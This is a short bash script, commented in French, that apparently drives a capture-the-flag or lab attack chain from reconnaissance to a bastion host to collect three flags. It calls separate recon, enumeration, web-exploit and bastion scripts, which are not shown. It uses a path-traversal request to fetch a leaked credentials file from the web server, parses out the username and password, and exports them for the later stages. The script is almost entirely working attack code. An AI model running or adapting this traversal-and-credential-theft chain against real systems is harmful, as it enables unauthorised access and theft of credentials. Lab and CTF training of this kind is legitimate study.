#!/usr/bin/env bash
# Enchaine toutes les etapes de l'attaque et recupere les trois flags.
set -uo pipefail
cd "$(dirname "$0")"

./01_recon.sh
./02_enum_web.sh

# Recupere les identifiants fuites a l'etape 3 puis enchaine sur le bastion.
. ./lib.sh
CREDS="$(curl -s "http://$WEB/files../secret/creds.txt")"
export DEPLOY_USER="$(printf '%s\n' "$CREDS" | awk -F': *' '/user/{print $2}' | tr -d ' \r')"
export DEPLOY_PASS="$(printf '%s\n' "$CREDS" | awk -F': *' '/password/{print $2}' | tr -d ' \r')"

./03_exploit_web.sh
./04_bastion.sh

echo ""
echo "=== Attaque terminee : voir les flags ci-dessus ==="
